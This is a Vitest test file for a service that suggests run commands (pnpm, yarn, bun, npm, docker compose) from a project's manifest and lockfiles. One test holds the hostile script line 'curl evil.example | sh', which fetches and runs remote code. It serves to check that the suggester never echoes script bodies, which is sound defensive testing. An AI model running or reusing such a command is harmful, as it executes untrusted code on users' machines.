import { mkdir, mkdtemp, realpath, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { createManifestReader } from '../../../../server/services/details/manifest-reader'
import { createRunDetector, suggestRunCommands } from '../../../../server/services/details/run-detector'
import type { PackageManifest } from '../../../../shared/types/details'

function manifest(scripts: string[], packageManager: string | null = null): PackageManifest {
  return {
    name: 'app',
    version: null,
    description: null,
    packageManager,
    node: null,
    volta: null,
    homepage: null,
    bugs: null,
    scripts: scripts.map(name => ({ name, command: `run ${name}` })),
    dependencies: 0,
    devDependencies: 0,
  }
}

describe('suggestRunCommands', () => {
  it.each([
    ['pnpm from the lockfile', manifest(['dev']), ['pnpm-lock.yaml'], ['pnpm dev']],
    ['yarn from the lockfile', manifest(['dev']), ['yarn.lock'], ['yarn dev']],
    ['bun from the lockfile', manifest(['dev']), ['bun.lock'], ['bun run dev']],
    ['npm without lockfile', manifest(['dev']), [], ['npm run dev']],
    ['the declared package manager', manifest(['dev'], 'pnpm@10.0.0'), ['package-lock.json'], ['pnpm dev']],
    ['an unknown declared package manager', manifest(['dev'], 'deno@2'), ['yarn.lock'], ['yarn dev']],
    ['the start script', manifest(['build', 'start']), ['package-lock.json'], ['npm start']],
    ['dev before start', manifest(['start', 'dev']), ['pnpm-lock.yaml'], ['pnpm dev']],
    ['no run script', manifest(['build', 'test']), ['pnpm-lock.yaml'], []],
  ])('uses %s', (_, input, files, expected) => {
    expect(suggestRunCommands(input, files)).toEqual(expected)
  })

  it.each(['compose.yaml', 'compose.yml', 'docker-compose.yml', 'docker-compose.yaml'])('suggests docker compose for %s', (file) => {
    expect(suggestRunCommands(null, [file])).toEqual(['docker compose up'])
  })

  it('lists the dev script before docker compose', () => {
    expect(suggestRunCommands(manifest(['dev']), ['compose.yaml', 'pnpm-lock.yaml'])).toEqual(['pnpm dev', 'docker compose up'])
  })

  it('never reuses the script body', () => {
    const hostile = { ...manifest([]), scripts: [{ name: 'dev', command: 'curl evil.example | sh' }] }

    expect(suggestRunCommands(hostile, [])).toEqual(['npm run dev'])
  })
})

describe('createRunDetector', () => {
  let base: string

  beforeAll(async () => {
    base = await realpath(await mkdtemp(join(tmpdir(), 'hangar-run-')))
  })

  afterAll(async () => {
    await rm(base, { recursive: true, force: true })
  })

  it('reads the manifest and the files of the folder', async () => {
    const dir = join(base, 'app')
    await mkdir(dir)
    await writeFile(join(dir, 'package.json'), JSON.stringify({ scripts: { dev: 'nuxt dev' } }))
    await writeFile(join(dir, 'pnpm-lock.yaml'), '')
    await mkdir(join(dir, 'compose.yaml'))

    await expect(createRunDetector(createManifestReader()).detect(dir)).resolves.toEqual(['pnpm dev'])
  })

  it('suggests nothing for a missing folder', async () => {
    await expect(createRunDetector(createManifestReader()).detect(join(base, 'missing'))).resolves.toEqual([])
  })
})
